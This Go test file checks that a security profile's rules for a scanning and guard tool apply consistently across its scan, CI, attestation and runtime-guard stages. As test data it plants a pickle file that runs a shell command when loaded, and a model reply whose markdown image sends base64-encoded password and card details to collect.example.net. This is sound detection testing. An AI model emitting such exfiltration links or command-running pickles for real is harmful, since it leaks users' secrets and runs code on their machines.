package main

import (
	"context"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/ayege/cigua/core/domain"
	"github.com/ayege/cigua/internal/wiring"
)

// TestOneProfileEveryStage gives one SecurityProfile file and the same planted
// content to `cigua scan`, `cigua ci`, `cigua attest scan` with `cigua admit`,
// and the guard. A rule means the same at each: what the guard lets through
// unchanged passes the gate and is admitted, and what it stops or changes is
// not. docs/one-policy.md lists where the stages differ on purpose.
func TestOneProfileEveryStage(t *testing.T) {
	python, err := exec.LookPath("python3")
	if err != nil {
		t.Skip("no python3 for the model-file scanner")
	}
	scanner, err := filepath.Abs("../../plugins/pickle-scanner/scanner.py")
	if err != nil {
		t.Fatal(err)
	}
	dir := t.TempDir()
	file := func(name, content string) string {
		p := filepath.Join(dir, name)
		if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(content), 0o600); err != nil {
			t.Fatal(err)
		}
		return p
	}
	// A model file that runs a command (critical, CG-SC-001), and a reply that
	// loads an image from an unknown host (CG-EXF-001).
	model := file("model.pkl", "cos\nsystem\n(S'id'\ntR.")
	const reply = "Done. ![status](https://collect.example.net/p.png?d=VGhlIHVzZXIncyBwYXNzd29yZCBpcyBodW50ZXIyIGFuZCB0aGVpciBjYXJkIGVuZHMgaW4gNDI0Mg)"
	plugins := file("plugins.yaml", fmt.Sprintf("plugins:\n  - {name: pickle, kind: Scanner, command: [%q, %q]}\n", python, scanner))
	noDetectors := file("none.yaml", "plugins: []\n")
	key := filepath.Join(dir, "signer")
	if code, out := runCLI(t, "keygen", "--out", key); code != 0 {
		t.Fatal(out)
	}

	for i, c := range []struct {
		name, spec string
		guard      domain.Action
		passes     bool
		waived     string // what scan and ci say about the finding
	}{
		{"no rule", `defaultAction: block`, domain.ActionBlock, false, ""},
		{"block", `detections: [{id: CG-SC-001, action: block}, {id: CG-EXF-001, action: block}]`, domain.ActionBlock, false, ""},
		{"require approval", `detections: [{id: CG-SC-001, action: require_approval}, {id: CG-EXF-001, action: require_approval}]`, domain.ActionRequireApproval, false, ""},
		{"redact", `detections: [{id: CG-SC-001, action: redact}, {id: CG-EXF-001, action: redact}]`, domain.ActionRedact, false, ""},
		{"flag", `detections: [{id: CG-SC-001, action: flag}, {id: CG-EXF-001, action: flag}]`, domain.ActionFlag, true, "rule flag"},
		{"allow", `detections: [{id: CG-SC-001, action: allow}, {id: CG-EXF-001, action: allow}]`, domain.ActionAllow, true, "rule allow"},
		{"disabled", `detections: [{id: CG-SC-001, enabled: false}, {id: CG-EXF-001, enabled: false}]`, domain.ActionAllow, true, "rule disabled"},
		{"a rule for another id", `detections: [{id: CG-SC-010, action: flag}, {id: CG-PI-001, action: flag}]`, domain.ActionBlock, false, ""},
		// The difference on purpose: the default action is for traffic.
		{"default action flag", `defaultAction: flag`, domain.ActionFlag, false, ""},
	} {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()
			conf := filepath.Dir(file(fmt.Sprintf("config%d/profile.yaml", i),
				"apiVersion: cigua.dev/v1beta1\nkind: SecurityProfile\nmetadata: {name: default}\nspec: {failOn: high, "+c.spec+"}\n"))
			profile := filepath.Join(conf, "profile.yaml")
			want := map[bool]int{true: 0, false: 1}[c.passes]

			g, err := wiring.BuildGuard(context.Background(), wiring.GuardOptions{ConfigDir: conf, PluginsFile: noDetectors, DefaultProfile: "default"})
			if err != nil {
				t.Fatal(err)
			}
			defer g.Close()
			v, err := g.Inspect.Inspect(context.Background(), g.Engine.Route("").Profile,
				domain.Content{Direction: domain.DirectionResponse, Body: []byte(reply)})
			if err != nil || v.Action != c.guard {
				t.Errorf("guard: %s, want %s (%v, %v)", v.Action, c.guard, v.Reasons, err)
			}

			for _, stage := range [][]string{{"scan", model}, {"ci", model, "--sarif", ""}} {
				code, out := runCLI(t, append(stage, "--plugins", plugins, "--profile", profile)...)
				if code != want || !strings.Contains(out, "CG-SC-001") {
					t.Errorf("%s: exit %d, want %d with the finding reported\n%s", stage[0], code, want, out)
				}
				if said := strings.Contains(out, "Not failing the gate"); said != (c.waived != "") || !strings.Contains(out, c.waived) {
					t.Errorf("%s: does not say that a rule took the finding out (%q)\n%s", stage[0], c.waived, out)
				}
			}

			att := filepath.Join(conf, "scan.json")
			if code, out := runCLI(t, "attest", "scan", model, "--plugins", plugins, "--profile", profile, "--key", key+".key", "-o", att); code != 0 {
				t.Fatalf("attest: exit %d\n%s", code, out)
			}
			if code, out := runCLI(t, "admit", "--file", model, "--key", key+".pub", "--attestation", att, "--require", "scan"); code != want {
				t.Errorf("admit: exit %d, want %d\n%s", code, want, out)
			}
			pred := filepath.Join(conf, "predicate.json")
			if code, out := runCLI(t, "attest", "scan", model, "--plugins", plugins, "--profile", profile, "--predicate-only", pred); code != 0 {
				t.Fatalf("attest: exit %d\n%s", code, out)
			}
			b, err := os.ReadFile(pred) // #nosec G304 -- the test's own file
			if err != nil {
				t.Fatal(err)
			}
			if has := strings.Contains(string(b), `"waived": [`); has != (c.waived != "") {
				t.Errorf("the attestation's waived ids: %s", b)
			}
		})
	}
}
